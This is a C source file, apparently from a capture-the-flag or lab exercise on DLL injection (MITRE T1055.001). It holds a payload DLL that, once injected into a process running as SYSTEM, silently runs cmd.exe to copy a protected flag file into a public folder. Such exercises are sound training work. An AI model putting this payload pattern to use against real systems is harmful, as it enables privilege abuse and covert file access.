/*
 * T1055.001 Challenge – Payload DLL
 * When injected into the target process (running as SYSTEM), copies the flag.
 * Compile (MinGW): x86_64-w64-mingw32-gcc -shared -o payload.dll payload_dll.c
 */
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r) {
    if (reason == DLL_PROCESS_ATTACH) {
        WinExec("cmd.exe /c copy /Y C:\\Windows\\System32\\flag_T1055_001.txt C:\\Users\\Public\\flag.txt", SW_HIDE);
    }
    return TRUE;
}
